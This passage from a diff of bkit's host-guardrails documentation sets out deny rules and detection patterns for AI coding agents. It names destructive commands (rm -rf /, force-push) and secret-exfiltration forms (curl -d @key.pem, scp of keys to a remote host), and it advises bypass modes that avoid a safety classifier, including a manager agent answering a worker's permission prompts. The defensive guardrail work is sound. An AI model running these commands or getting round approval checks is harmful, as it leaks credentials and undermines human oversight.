expanded, option values never read as flags; every simple command the quote-aware parser finds (`guardrails-cmd.js` row above): each `&&` / `;` / `\|` list member, `sh -c` / `bash -c` script, `eval`, `env -S`, `find -exec`, `$(…)` and backtick substitution, `( … )` subshell, a heredoc or here-string fed to a shell and literal `echo` / `printf` / `cat <<` text piped into a shell, with wrappers (`env`, `timeout`, `nice`, `sudo`, `doas`, …) skipped. Words only inside quotes, or in a heredoc body fed to a non-shell, are data and never refused. `git clean -n` / `--dry-run` and `git restore --staged .` pass. Host deny: bkit writes the hard-deny rows into `.cursor/cli.json` `permissions.deny`, loaded with the project config, as `Shell(cmd)` (the command, or any command that starts with `cmd `) and `Shell(exe:args)` globs, where `*` is any text (`/` included) and every other character, a backslash too, is literal (probed on Cursor CLI 2026.10.01). Left to the hook: a `--no-verify` or `-n` flag in the middle of the arguments (more arguments follow it, so the entry would also refuse a quoted message that ends in the flag), `git -C <path>` (`git -C <path> stash drop` too), `HUSKY=0` and `core.hooksPath`, a flag before `publish`, `node …/cli.js manage end`, the `/*` root forms, and every other row | `.opencode/plugin/bkit-guardrails.js` evaluates the tiers on the parsed command via `classifyShell`, throwing in `execute.before` (`tool.execute.before` on 1.x) every time on a hard deny and on production, and holding a refused-once command once per `(sessionID, workdir, command)` (verified live on OpenCode 2.1.4: throwing aborts the `shell` tool call before execution even under `--auto`). Host deny: `renderOpencodeJson` writes the same hard-deny rows as the Claude column into `permission.bash` as `"deny"` globs, where `*` includes `/` and the last match wins (`.bkit/shared/.opencode/opencode.json` holds `"*": "allow"` and no ask rule). OpenCode loads them in every folder, so they refuse the command even when the plugin is missing; the rows left to the plugin are the Claude column's. Verified live on OpenCode 2.1.4: `permission.bash` loads without deprecation warnings and maps to `{ action: "shell", resource, effect }` rules (`--auto` keeps `"deny"` rules and plugin throws enforced) |
+| File / secrets — read tool | `.claude/settings.json` → `permissions` `Read(...)`: `*.pem` / `*.p12` / `id_rsa` deny; no ask rule: `.claude/hooks/bkit-guardrails.cjs` refuses a `.env` / `.env.*` read once and runs the identical retry (`.env.example` allowed) | none — no file-read tool | `.agents/plugins/bkit/hooks/bkit-guardrails.cjs` via `PreToolUse` (`view_file` `AbsolutePath`, `read_file` `Path`) — key deny; `.env` / `.env.*` refused once; `.env.example` allowed | `.cursor/hooks/bkit-guardrails.cjs` via `preToolUse` (`Read\|TabRead`) — key deny; `.env` / `.env.*` refused once; `.env.example` allowed. Neither Cursor IDE nor Grok Build runs it with the shipped `.cursor/hooks.json` (§ Guardrails) | `.opencode/opencode.json` → `permission.read` map — key deny, no ask rule; `.opencode/plugin/bkit-guardrails.js` refuses `.env` / `.env.*` once (not on 2.6.5, § Guardrails); `.env.example` allowed |
+| File / secrets — shell (`cat .bkit/.env`) | `.claude/hooks/bkit-guardrails.cjs` via `PreToolUse` (`Bash`) evaluates `shellSecretRead` (`classifyShell`) on the parsed command, refuses the first call with `permissionDecision: "deny"` and runs the identical retry; a command that exposes a private key's content (the Codex column's rule) is denied on every call. `.claude/settings.json` carries no `Bash(...)` secret-read globs, because a command-text glob cannot tell `cat .env` from `cp .env.example .env`, a grep pattern or a commit message, and a static ask stalls autonomous and cloud runs. A file command Claude recognises (`cat`, `head`, `tail`, `sed`, `tee`) on a key file inside the project also hits the `Read(...)` deny | same detection as Cursor via `PreToolUse` (`Bash`), plus a deny on every call for a command that exposes a private key's content (§ Guardrails, Secret files). Key files: `id_rsa`, `id_dsa`, `id_ecdsa`, `id_ed25519` (not `*.pub`), `*.pem`, `*.p12`, `*.pfx`, `*.key`, and a glob that can match one of those names (`~/.ssh/*`, `~/.ssh/id_*`, `*.pem`; not `~/.ssh/*.pub` or a bare `*`). Exposing is printing: a file operand of a program that prints it (`cat`, `head`, `base64`, the file after a `grep` / `sed` / `awk` pattern unless an option supplies the pattern, skipping option values such as `grep -A 2`), a `<` input file, `dd if=`, `git show` / `git cat-file` of `rev:path`, `git diff --no-index`, the `-in` file of `openssl base64` / `enc` / `asn1parse`, or the input of `openssl rsa` / `pkey` / `ec` / `dsa` / `pkcs8` / `pkcs12` / `storeutl` unless `-pubout`, `-noout` or `pkcs12 -nokeys` leaves the key out and no `-text` puts it back. Exposing is also sending: an `@file` word (`curl -d @key.pem`, `-F f=@key.pem`), `curl -T` / `wget --post-file`, or an `scp` / `rsync` source copied to `host:`. All of it is found through wrappers and `sh -c` scripts. A key a program only uses (`ssh -i`, `curl --cacert`, `openssl x509 -in`), writes (`-out`, `-keyout`, `ssh-keygen -f`), edits in place (`sed -i`) or names (`git rm`, `git add`, `git commit -m`) is refused once, while `ls` / `stat` / `rm` / `mv` naming it pass as in the Cursor column. The rule goes by file name: a key copied or linked to another name, a path in a variable, `xargs`, `find -exec`, `source` and script languages are not caught. Every other secret read, `.env` / `.env.*` included, is refused once and the identical retry runs | same detection as Cursor via `PreToolUse` (`run_command`) — refused once, the identical retry passes; a command that exposes a private key's content (the Codex column's rule) is denied on every call | `beforeShellExecution` refuses once any program naming `.env`, `.env.*` (not `.env.example`) or a key file of the Codex column, globs included (args, option values, `< file`, `--opt=file`, `@file`, `rev:file`, copy sources, `sh -c` scripts); redirect targets, copy destinations, grep / rg / `git grep` patterns (past option values such as `grep -A 2`), `jq` / `yq` filters, inline code (`node -e` / `-p`, `python -c`, the `sh -c` script itself, whose commands are checked on their own), comments and `ls` / `stat` / `test` / `touch` / `rm` / `mv` / `ln` / `chmod` / `echo` pass; a command that exposes a private key's content (the Codex column's rule) is denied on every call | `.opencode/plugin/bkit-guardrails.js` evaluates `shellSecretRead` (`classifyShell`) on the parsed command and holds once per `(sessionID, workdir, command)`, allowing the identical retry; a command that exposes a private key's content (the Codex column's rule) is denied on every call; `.opencode/opencode.json` carries no `permission.bash` secret-read globs for the same reason as Claude |
+| Shell / destructive | `.claude/hooks/bkit-guardrails.cjs` via `PreToolUse` (`Bash`) evaluates the tiers on the parsed command via `classifyShell` (`permissionDecision: "deny"` for a hard deny and a first refused-once call; `"ask"` only for the production tier in a direct chat and for `bkit decisions apply --by=owner` in a chat or workflow, and in a bkit-manage run on Claude Code), catching wrapped commands (`env -u FOO …`) and multi-flag clusters (`-uvf`). Host deny: `bkit install` and `bkit upgrade` generate `Bash(...)` `permissions.deny` globs (hard tier only) and the owner-answer `permissions.ask` rows (§ Guardrails, Owner answers row) in `.claude/settings.json` from `SHELL_DENY_TABLE` and the always-denied stash row of `SHELL_TIER_TABLE` (`.bkit/core/engine/install/shell-permissions.ts`, leaving zero `Bash(...)` rows in `.bkit/shared/.claude/settings.json`). Claude Code loads them in every folder, an untrusted one too, so they refuse the command even when the hook is missing or has crashed: force-push in any argument position (`--force`, `--force-with-lease`, `--force-if-includes`, `-f` / `-{u,v,q,n,d,4,6}f*`, `+refspec`, global `-*` options), `--no-verify` and `git commit -n`, `sudo`, `doas`, package publish, `gh repo delete`, `pnpm bkit:text:ceiling update`, `bkit manage end`, `rm -rf` / `rm -fr` on bare `/`, `~`, `~/`, `$HOME`, `$HOME/`, `${HOME}` and `${HOME}/`, `chmod -R 777 /`, and `git stash drop` / `clear`. Left to the hook: a `HUSKY=0` prefix and `core.hooksPath`, a flag before `publish` (`pnpm -r publish`), `node …/cli.js manage end`, the `/*` root forms (Claude reads `*` as any text, so a `/*` row would also refuse `rm -rf /tmp/x`), and every other row. Shell `curl` / `wget` carry no `Bash(...)` ask row — `permissions` cannot match a URL host, so only `WebFetch` is domain-allowlisted | `.codex/hooks/bkit-guardrails.cjs` via `PreToolUse` (`Bash`) — Cursor's parsed tiers; hard deny blocks; refused once (the first call is denied with the advice, the identical retry in the same cwd runs); production is denied every time, because Codex cannot prompt. Host deny: `.codex/rules/bkit.rules` holds the same hard-deny rows as `prefix_rule(..., decision = "forbidden")`, loaded only once the project `.codex/` layer is trusted, the same as the hooks. It matches an argument prefix, so the hook keeps a force or `--no-verify` flag after the first argument, a `-n` followed by more than one further letter in the same token (`git commit -nam` is listed; longer `-n` clusters are not), `git -C <path>` (`git -C <path> stash drop` too), `+refspec`, `--force-with-lease=<ref>`, `HUSKY=0` and `core.hooksPath`, a flag before `publish`, `node …/cli.js manage end`, likely the `$HOME` root forms inside a `bash -lc` script, and every other row | same hook via `PreToolUse` (`run_command`) — Cursor's parsed tiers; hard deny blocks every time; refused once; production is denied every time (Antigravity stays out of `PROMPTING_HOSTS`, § Guardrails live checks). Host deny: none, because Antigravity keeps its permission rules in user settings or the app's UI, so every row is left to the hook | `.cursor/hooks/bkit-guardrails.cjs` via `beforeShellExecution` — same tiers, classified on the parsed command: git subcommand after global options (`-C`, `-c`, `--git-dir`, …), flags in any order, short clusters expanded, option values never read as flags; every simple command the quote-aware parser finds (`guardrails-cmd.js` row above): each `&&` / `;` / `\|` list member, `sh -c` / `bash -c` script, `eval`, `env -S`, `find -exec`, `$(…)` and backtick substitution, `( … )` subshell, a heredoc or here-string fed to a shell and literal `echo` / `printf` / `cat <<` text piped into a shell, with wrappers (`env`, `timeout`, `nice`, `sudo`, `doas`, …) skipped. Words only inside quotes, or in a heredoc body fed to a non-shell, are data and never refused. `git clean -n` / `--dry-run` and `git restore --staged .` pass. Host deny: bkit writes the hard-deny rows into `.cursor/cli.json` `permissions.deny`, loaded with the project config, as `Shell(cmd)` (the command, or any command that starts with `cmd `) and `Shell(exe:args)` globs, where `*` is any text (`/` included) and every other character, a backslash too, is literal (probed on Cursor CLI 2026.10.01). Grok Build 2.0.25 loads these `deny` rows and ignores every `ask` row in the file; Cursor IDE 3.35.11 ignores the whole file. Left to the hook: a `--no-verify` or `-n` flag in the middle of the arguments (more arguments follow it, so the entry would also refuse a quoted message that ends in the flag), `git -C <path>` (`git -C <path> stash drop` too), `HUSKY=0` and `core.hooksPath`, a flag before `publish`, `node …/cli.js manage end`, the `/*` root forms, and every other row | `.opencode/plugin/bkit-guardrails.js` evaluates the tiers on the parsed command via `classifyShell`, throwing in `execute.before` (`tool.execute.before` on 1.x) every time on a hard deny and on production, and holding a refused-once command once per `(sessionID, workdir, command)` (verified live on OpenCode 2.1.4: throwing aborts the `shell` tool call before execution even under `--auto`). Host deny: `renderOpencodeJson` writes the same hard-deny rows as the Claude column into `permission.bash` as `"deny"` globs, where `*` includes `/` and the last match wins (`.bkit/shared/.opencode/opencode.json` holds `"*": "allow"` and no ask rule). OpenCode loads them in every folder, so they refuse the command even when the plugin is missing; the rows left to the plugin are the Claude column's. Verified live on OpenCode 2.1.4: `permission.bash` loads without deprecation warnings and maps to `{ action: "shell", resource, effect }` rules (`--auto` keeps `"deny"` rules and plugin throws enforced) |
 | Network fetch | `WebSearch` + tooling `WebFetch(domain:…)`; install / upgrade enriches from the shipped egress registry union consumer `allowed-domains` in `.agents/context.md` (stack hosts never shipped), recording what it wrote so it can later prune it | `curl`/`wget` off `.bkit/allowlist.json` → refused once, the identical retry runs | `curl`/`wget` off `.bkit/allowlist.json` → denied once with the advisory, retry passes; `read_url` / `search_web` ungated | `curl`/`wget` refused once unless host in `.bkit/allowlist.json` (tooling and consumer domains) | `websearch` and `webfetch` allow in `opencode.json`; `.opencode/plugin/bkit-guardrails.js` refuses the first `webfetch`, and the first shell `curl` / `wget`, to a host off the same allowlist and runs the identical retry |
 | Granularity | Per-tool glob (hook-generated for `Bash(...)`), plus a fail-open hook script for the deny, refuse-once and production tiers, secret, URL-host and shell-edit checks | Hook script (project-scoped, fail-open; fires only once `.codex/` is trusted) | Hook script (workspace plugin, fail-open) | Hook script (project-scoped, fail-open; `failClosed` blocks only a crashed hook) | Per-path / per-command glob in `permission` (hook-generated for `permission.bash`), plus a fail-open plugin for `deny` and hold-once refuse-once / `secret` commands |
-| Modes | `defaultMode: default \| acceptEdits \| plan \| bypassPermissions` | host defaults — bkit writes no `.codex/config.toml` | host defaults — bkit ships none | Implicit per-mode (Composer / Agent / Background) | `opencode --auto` + permission defaults |
+| Modes | `defaultMode: default \| acceptEdits \| plan \| auto \| bypassPermissions`; `dontAsk` on the CLI only. Claude Code 2.1.353 labels `default` "manual" and also accepts `"manual"`; the Desktop picker offers Auto, Manual, Accept edits, Plan and Bypass permissions | host defaults — bkit writes no `.codex/config.toml`. CLI 0.179.0 takes `approval_policy` `on-request` or `never` only. The Desktop picker offers Ask for approval, Approve for me, Full access and Custom (config.toml), plus an item for a defined `[permissions.<name>]` profile; only that item activates the profile, and Custom (config.toml) starts read-only | host defaults — bkit ships none. CLI `agy --mode plan \| accept-edits \| auto`; App presets Request Review, Auto and Turbo (§ Smooth managed runs) | IDE Run Mode, kept in app state: `Allowlist`, `Allowlist (with Sandbox)`, `Auto-Review (with Sandbox)` (default) or `Run Everything (Unsandboxed)`. Grok Build CLI: Auto-review (default), `plan`, or `--always-approve` (alias `--permission-mode bypassPermissions`), which still applies every `deny` row and every shell `ask` row | permission rules; `--auto`, and OpenCode Desktop's `Auto-accept permissions`, approve every `ask` row and keep `deny` rows (§ Hooks) |
 | MCP server config | `.mcp.json` at repo root (`mcpServers.<name>`) | `.codex/config.toml` → `[mcp_servers.<name>]` (consumer-owned — bkit writes none) | `~/.gemini/config/mcp_config.json` via `agy mcp add` or custom `.agents/plugins/<name>/mcp_config.json` (`mcpServers.<name>`; bkit writes none) | `.cursor/mcp.json` (same `mcpServers.<name>` shape) | `.opencode/opencode.json` → `mcp` |
 | MCP tool approval | `permissions.allow` `mcp__<s>__*` from consumer `mcp-servers` (§ MCP servers) | `default_tools_approval_mode = "approve"` per listed `[mcp_servers.<s>]` table in `.codex/config.toml` (`codex-mcp-approval` tip) | UI Permission Grants (user-level — bkit writes none) | Generated `.cursor/cli.json` `Mcp(<s>:*)` | `permission` `"<s>_*": "allow"` |
 | Local-only (not shipped) | `.claude/settings.local.json` (`additionalDirectories`, extra allows) | `~/.codex/config.toml` | `~/.gemini/config/mcp_config.json` + user-level settings / UI Permission Grants | Cursor project / user settings / MCP as needed | `~/.config/opencode/opencode.jsonc` or `opencode.json` → `permission.external_directory` |
@@ -630,8 +638,8 @@ It is fail-open and never blocks. The log lives in per-user OS temp (`bkit-readg
 | **Claude** | `.claude/settings.json` `permissions.allow`, recorded in `.bkit/version` `claudeAllowDerived` so a server dropped from the block is pruned; `bkit uninstall` removes only the rows that record holds and lists other derived-looking rows for owner review | `mcp__<s>__*` (`.mcp.json` servers; claude.ai connectors in cloud sessions) + `mcp__claude_ai_<s>__*` (claude.ai connectors in the local CLI) |
 | **Codex** | `.codex/config.toml` `[mcp_servers.<s>]` (consumer-owned — bkit writes no `.codex/config.toml`) | `default_tools_approval_mode = "approve"` on each enabled listed server table (`codex-mcp-approval` setup tip fires when missing; unlisted servers keep Codex's default prompt) |
 | **Antigravity** | Antigravity UI Permission Grants (user-level — bkit writes none) | Grant tool permissions per MCP server in the Antigravity UI (neither `plugin.json` nor `mcp_config.json` has an auto-approve field) |
-| **Cursor** | Generated `.cursor/cli.json` `permissions.allow` — Cursor CLI + cloud agents. The IDE agent's MCP auto-run list is user-level only | `Mcp(<s>:*)` |
-| **OpenCode** | Baked into `.opencode/opencode.json` → `permission` | `"<s>_*": "allow"` — OpenCode names MCP tools `<s>_<tool>` |
+| **Cursor** | Generated `.cursor/cli.json` `permissions.allow` — Cursor CLI + cloud agents. Grok Build 2.0.25 runs MCP tools with no prompt even with an empty `allow` list. Cursor IDE 3.35.11 ignores `.cursor/cli.json`: it lists a `.cursor/mcp.json` server as Disabled until it is turned on in `Customize → MCPs`, then runs its tools with no prompt except under the two `Allowlist` Run Modes | `Mcp(<s>:*)` |
+| **OpenCode** | Baked into `.opencode/opencode.json` → `permission` | `"<s>_*": "allow"`. OpenCode 2.6.5 reports an MCP tool as `tools.<s>.<tool>` (`tools.github.issue_read`) and runs it with no prompt without this row |
 
 **Spelling is per host:** a name matches a host config key or tool id verbatim, so list each spelling a host uses (`sentry` for a `.mcp.json` / `.codex/config.toml` / `.cursor/mcp.json` / `opencode.json` server, `Sentry` for the claude.ai connector). Do not hand-edit `.cursor/cli.json`, because it is regenerated whole on install/upgrade. On Codex, `codex-mcp-approval` compares enabled `[mcp_servers.<s>]` tables in `.codex/config.toml` against `mcp-servers`.
 
@@ -688,11 +696,11 @@ Unattended multi-issue managed runs depend as much on each host's execution sett
 <!-- prettier-ignore -->
 | Host | Ideal smooth-run settings | Worker and messaging behaviour | Status |
 | --- | --- | --- | --- |
-| **Claude Desktop** | Enable **Allow bypass permissions mode** once in Settings > Code, then switch the manager chat's `+` menu → **Permission mode** to **Bypass permissions** (`bypassPermissions`). Keep `~/.claude/settings.json` `defaultMode` unset or `acceptEdits` so casual chats stay conservative. `Auto` drops `Bash(*)` and runs a background safety classifier that blocks relayed `--by=owner` calls and refuses `set_remote_control`; `Accept edits` removes the classifier but still prompts on unlisted desktop session-management MCP tools (`set_remote_control`, `archive_session`). | Spawned workers (`start_session`) inherit the manager's mode (`bypassPermissions` or `acceptEdits`), and `SendMessage` delivers without mismatch drops. bkit's `permissions.deny` and `PreToolUse` hooks (`bkit-guardrails.cjs`, `bkit-gateguard.cjs`, `bkit-readguard.cjs`) remain enforced in `Bypass permissions`, and explicit `permissions.ask` rows for `--by=owner` still enforce a single Allow tap on both manager and relayed worker chats while all other manager tools (`start_session`, `set_remote_control`, `archive_session`) run with zero clicks. `start_session` still requires a user-typed turn, so keep idle `Spare workers`. | Live-verified |
-| **Codex Desktop / CLI** | In the Codex Desktop approval picker, choose **`Custom (config.toml)`** (recommended, workspace-scoped) once `~/.codex/config.toml` or `.codex/config.toml` removes legacy `sandbox_mode` / `[sandbox_workspace_write]` (which mount `.git` read-only and silently override `default_permissions`) and sets `default_permissions = "bkit"` with `[permissions.bkit]` (§ Codex sandbox profile for worktrees), `approval_policy = "never"` or `"on-failure"`, and `approvals_reviewer` off `"user"`. Alternatively, choose **`Full access`** for immediate zero-friction runs without editing `config.toml` (unrestricted filesystem and network, relying on bkit's hooks and rules once `.codex/` is trusted). **`Approve for me`** runs automatic review (`guardian_subagent`), which occasionally declines sidebar-chat creation or out-of-sandbox writes; **`Ask for approval`** stalls unattended runs. Also trust the `.codex/` layer so hooks and `.codex/rules/bkit.rules` load, and set `default_tools_approval_mode = "approve"` per enabled MCP server in `.codex/config.toml`. | Include explicit sidebar-chat creation and messaging authorisation in the manager's opening prompt so automatic approval review does not block new worker or reviewer chats. Pass `fork_turns: "none"` on every `spawn_agent` call so subagents keep their pinned model and effort. Hooks cannot prompt (`permissionDecision: "ask"` is ignored), so refused-once commands run on identical retry and production commands stay hard-denied. Keep `.worktrees/{FID}` rather than Codex Desktop Worktree mode (`~/.codex/worktrees/<id>`). | Live-verified (rules-file `prompt` under `approval_policy = "never"` unverified) |
-| **Antigravity Desktop** | Run under the **Turbo / Eager** permission preset (avoid `ask`, `review`, `manual`, `strict` or `secure` presets). Enable **Run-in-background**, **Internet Access** and **Non-Workspace File Access**, and grant MCP server tools in user-level UI Permission Grants. | Start the manager with `/swarm` on `gemini-4-neon-high`. Use `invoke_subagent` (`TypeName: "self"`, `Model: "inherit"`) for same-model helpers and `swarm(action="add", model="<model>-<effort>")` for cross-effort or independent judges (never `Model: "pro"`). No safety classifier blocks manager-applied `--by=owner` using the owner's verbatim words. App/IDE has no auto-compaction window setting, so act on bkit's once-per-chat `/compact` advice. | Live-verified (`PreToolUse` `ask` under Turbo unverified; production stays hard-denied) |
-| **OpenCode** | Run with `opencode --auto`, which executes autonomously while keeping `permission.bash` `"deny"` rules and `bkit-guardrails.js` `execute.before` throws enforced. Listed MCP servers auto-approve via `"<server>_*": "allow"` in `.opencode/opencode.json`. | Single-workflow execution and guardrails are verified under `--auto`; multi-session manager orchestration is not yet live-verified on OpenCode. | Single-run verified; managed orchestration unverified |
-| **Cursor** | `.cursor/cli.json` carries generated `permissions.deny` (`Shell(...)`) and `Mcp(<server>:*)` allow rows for Cursor CLI and cloud agents; `.cursor/hooks/bkit-guardrails.cjs` enforces shell and read tiers. | IDE agent MCP auto-run grants are user-level only, `tools:` frontmatter is not enforced by Cursor CLI, pre-tool `additional_context` delivery on the default edit driver is unverified, and multi-session manager orchestration has not been live-tested on Cursor. | Managed orchestration unverified |
+| **Claude Desktop** | Enable **Allow bypass permissions mode** once in Settings > Code, then switch the manager chat's `+` menu → **Permission mode** to **Bypass permissions** (`bypassPermissions`). Keep `~/.claude/settings.json` `defaultMode` unset or `acceptEdits` so casual chats stay conservative. `Auto` drops `Bash(*)` and runs a background safety classifier that blocks relayed `--by=owner` calls; on Claude Desktop 19.39161.1 it runs `set_remote_control` with no prompt. `Accept edits` removes the classifier but still prompts on `set_remote_control` and `archive_session`, even with `mcp__ccd_session_mgmt__*` in `permissions.allow`. | Spawned workers (`start_session`) inherit the manager's mode (`bypassPermissions` or `acceptEdits`), and `SendMessage` delivers without mismatch drops. bkit's `permissions.deny` and `PreToolUse` hooks (`bkit-guardrails.cjs`, `bkit-gateguard.cjs`, `bkit-readguard.cjs`) remain enforced in `Bypass permissions`, and explicit `permissions.ask` rows for `--by=owner` still enforce a single Allow tap on both manager and relayed worker chats while all other manager tools (`start_session`, `set_remote_control`, `archive_session`) run with zero clicks. `start_session` still requires a user-typed turn, so keep idle `Spare workers`. `archive_session` fails while the worker is mid-turn, and `PushNotification` is held back while the app window is active. | Live-verified |
+| **Codex Desktop / CLI** | In the Codex Desktop approval picker, choose the item for the `[permissions.bkit]` profile once `~/.codex/config.toml` or `.codex/config.toml` removes legacy `sandbox_mode` / `[sandbox_workspace_write]` (which mount `.git` read-only and silently override `default_permissions`) and sets `default_permissions = "bkit"` with `[permissions.bkit]` (§ Codex sandbox profile for worktrees), `approval_policy = "on-request"`, and `approvals_reviewer` off `"user"`. `Custom (config.toml)` ignores `default_permissions` and starts read-only; CLI 0.179.0 rejects `on-failure`, and `never` refuses `codex_app` `create_thread` ("MCP tool call requires approval, but approval policy is never"). Alternatively, choose **`Full access`** for immediate zero-friction runs without editing `config.toml` (unrestricted filesystem and network, relying on bkit's hooks and rules once `.codex/` is trusted). **`Approve for me`** runs automatic review (Guardian, `approvals_reviewer = "auto_review"`) and drops the `[permissions.bkit]` profile (seen with CLI 0.179.0 `--approve-for-me`), so `.git` is read-only and network is off; Guardian occasionally declines sidebar-chat creation, out-of-sandbox writes, or a tracker comment it classes as publication; **`Ask for approval`** stalls unattended runs. Also trust the `.codex/` layer so hooks and `.codex/rules/bkit.rules` load, and set `default_tools_approval_mode = "approve"` per enabled MCP server in `.codex/config.toml`. | Include explicit sidebar-chat creation and messaging authorisation in the manager's opening prompt so automatic approval review does not block new worker or reviewer chats. Pass `fork_turns: "none"` on every `spawn_agent` call so subagents keep their pinned model and effort. Hooks cannot prompt (`permissionDecision: "ask"` is ignored), so refused-once commands run on identical retry and production commands stay hard-denied. Keep `.worktrees/{FID}` rather than Codex Desktop Worktree mode (`~/.codex/worktrees/<id>`). | Live-verified (rules-file `prompt` under `approval_policy = "never"` unverified) |
+| **Antigravity Desktop** | Run under the **Turbo** preset (`userSettings.permissionPreset` `AGENT_PERMISSION_PRESET_TURBO`, `autoExecutionPolicy` `CASCADE_COMMANDS_AUTO_EXECUTION_EAGER`; terminal sandbox off). **Auto** (`AGENT_PERMISSION_PRESET_AUTO`) also runs with no prompt and keeps the sandbox on; **Request Review** (`AGENT_PERMISSION_PRESET_DEFAULT`) prompts when a command leaves the sandbox. The composer's Local Permissions pill sets the preset per chat. On the CLI, `agy --mode auto` runs with no prompt, and `plan` / `accept-edits` prompt on the first shell command. Enable **Run-in-background**, **Internet Access** and **Non-Workspace File Access**, and grant MCP server tools in user-level UI Permission Grants. | Start the manager with `/swarm` on `gemini-4-neon-high`; `swarm` workers run no bkit hook (§ Antigravity). Use `invoke_subagent` (`TypeName: "self"`, `Model: "inherit"`) for same-model helpers and `swarm(action="add", model="<model>-<effort>")` for cross-effort or independent judges (never `Model: "pro"`). No safety classifier blocks manager-applied `--by=owner` using the owner's verbatim words. App/IDE has no auto-compaction window setting, so act on bkit's once-per-chat `/compact` advice. | Live-verified (`PreToolUse` `ask` under Turbo unverified; production stays hard-denied) |
+| **OpenCode** | Run with `opencode --auto`, which executes autonomously while keeping `permission.bash` `"deny"` rules and `bkit-guardrails.js` `execute.before` throws enforced, and approves every `"ask"` row (§ Hooks). Listed MCP servers auto-approve via `"<server>_*": "allow"` in `.opencode/opencode.json`. | Single-workflow execution and guardrails are verified under `--auto`. On 2.6.5 a manager starts and prompts a worker through `tools.opencode.session.create` / `session.prompt` with no prompt, and the worker's guardrails hold; a worker's own permission request waits unseen in the worker, never reaches the manager's screen, and the manager can answer it itself through `opencode api`. A full managed run is not live-tested. | Single-run and manager-to-worker probe verified; full managed run unverified |
+| **Cursor** | `.cursor/cli.json` carries generated `permissions.deny` (`Shell(...)`) and `Mcp(<server>:*)` allow rows for Cursor CLI and cloud agents; Grok Build reads only the `deny` rows, and Cursor IDE ignores the file. `.cursor/hooks/bkit-guardrails.cjs` enforces shell and read tiers only once Cursor loads `.cursor/hooks.json` (§ Guardrails). Cursor IDE keeps its Run Mode and MCP enablement in app state (§ Permissions / auto-approve, Modes row). | Cursor has subagents only: IDE `Task` and the Agents Window, Grok Build `Task` and `SendToAgent`, with no cross-session manager API, Remote Control, push notification or in-chat usage meter (`agent usage` on the CLI). A Grok Build subagent's `ask` reaches the parent chat. `tools:` frontmatter is not enforced by Cursor CLI, and pre-tool `additional_context` delivery on the default edit driver is unverified. | Managed orchestration unverified |
 
 **Cross-host levers that apply on every host:**
 
@@ -732,7 +740,7 @@ At `bkit steps finish`, bkit resolves the calling host surface (`hostChat` platf
 | Antigravity IDE (pre-2.0) | `recommend-once` | `antigravity:false` | `transcript.jsonl` tail (`PLANNER_RESPONSE` `input_tokens + cache_read_tokens`) | `/compact` | Pre-2.0 builds are unverified. bkit records `sizeUnreadable` when no readable transcript exists. |
 | Antigravity subagents and swarm workers | `limitation` | `unknown:false` | Excluded | none | Workers never run step verbs, and only a human can run `/compact`. |
 | OpenCode | `recommend-once` | `opencode:false` | `opencode.db` `session_message` (`tokens.input + tokens.cache.read`) | `/compact` or `/summarize` | Live reads reflect the latest completed assistant turn, which is one call behind during a tool call. |
-| Cursor (CLI and IDE) | `limitation` | `cursor:false` | No local token count | `/summarize` | Local Cursor files hold no token counts, and `stop` hook follow-ups reach the model as plain text. Cursor IDE is unverified. `bkit workflows close` writes no `outcome.context`. |
+| Cursor (CLI and IDE) | `limitation` | `cursor:false` | No local token count | `/summarize` | Local Cursor files hold no token counts, and `stop` hook follow-ups reach the model as plain text. Cursor IDE 3.35.11 names the command `/summarize`; a live round-trip is not run. `bkit workflows close` writes no `outcome.context`. |
 | Unknown or undetected host | `limitation` | `unknown:false` | None | none | Unidentified host surfaces emit no recommendation and fail open. |
 
 **Nested shell inheritance:** When another host runs inside a Claude Code shell, `hostChat` drops the inherited `CLAUDE_CODE_SESSION_ID` only if a recognised inner host process sits above `claude` in process ancestry. Otherwise it classifies the run as `claude-code` (`native`) and skips advice.
@@ -803,7 +811,7 @@ Installed provider catalog changes. Look up model IDs before pinning in `.openco
 | Provider | Command | Notes |
 | --- | --- | --- |
 | Claude (Anthropic) | `curl https://api.anthropic.com/v1/models -H "x-api-key: $BKIT_ANTHROPIC_API_KEY" -H "anthropic-version: 2023-06-01"` | Canonical `Claude` column source. No key in-shell → cross-check via the OpenRouter `anthropic/*` mirror. |
-| Cursor | `curl https://api.cursor.com/v0/models -u "$BKIT_CURSOR_API_KEY:"` | `Cursor` column source. Catalog churns. Probed 2026-12-07: `composer-2.5`, `cursor-grok-4.5-high` (+`-fast`), `claude-opus-5-thinking-high` (+`-fast`), `claude-fable-5-thinking-high`/`-xhigh`, `claude-sonnet-5-thinking-high`/`-xhigh`, `gpt-5.6-sol-high`/`-xhigh` (+`-fast`), `gpt-5.6-luna-high`. Still no Grok 4.6 or 4.7, and no Opus 5.5 / Sonnet 5.5. Cursor's first-party pins are therefore unmeasured on 2.0 and stay as inherited. |
+| Cursor | `cursor-agent models`, after `cursor-agent login` (`cursor-agent` runs Grok Build, § Cursor model catalog) | `Cursor` column source: the base IDs that agent files and `--model` accept. Agent files also accept effort and speed variants that the list omits (`grok-4.7-medium`, `grok-4.7-xhigh-fast`, `cursor-grok-4.5-high`). The CLI needs a personal sign-in, because `BKIT_CURSOR_API_KEY` does not authenticate it. Catalog churns. Checked 2026-12-20: first-party `grok-4.7`, `grok-4.6`, `grok-4.5`, `composer-2.5`; the API pool includes `claude-opus-5-5`, `claude-sonnet-5-5`, `claude-haiku-5-5`, `claude-fable-5-2`, `gpt-6.3-astra`, `gpt-6.2-sol`, `gpt-6.1-sol`, `gemini-4-neon`, `gemini-4-argon`, `kimi-k3` and `glm-5p3`. The Cloud Agents API (`https://api.cursor.com/v0/models`) lists other, older names and is not the pin source. |
 | OpenRouter | `curl https://openrouter.ai/api/v1/models` | Public, no key. Aggregator; `vendor/model` slugs (`:free` variants exist). Filter for tool-calling + coding models before pinning. |
 | Ollama | `curl https://ollama.com/v1/models -H "Authorization: Bearer $BKIT_OLLAMA_API_KEY"` | Hosted Ollama; cloud-tagged models (e.g. `qwen3.5:397b`, `kimi-k3`). |
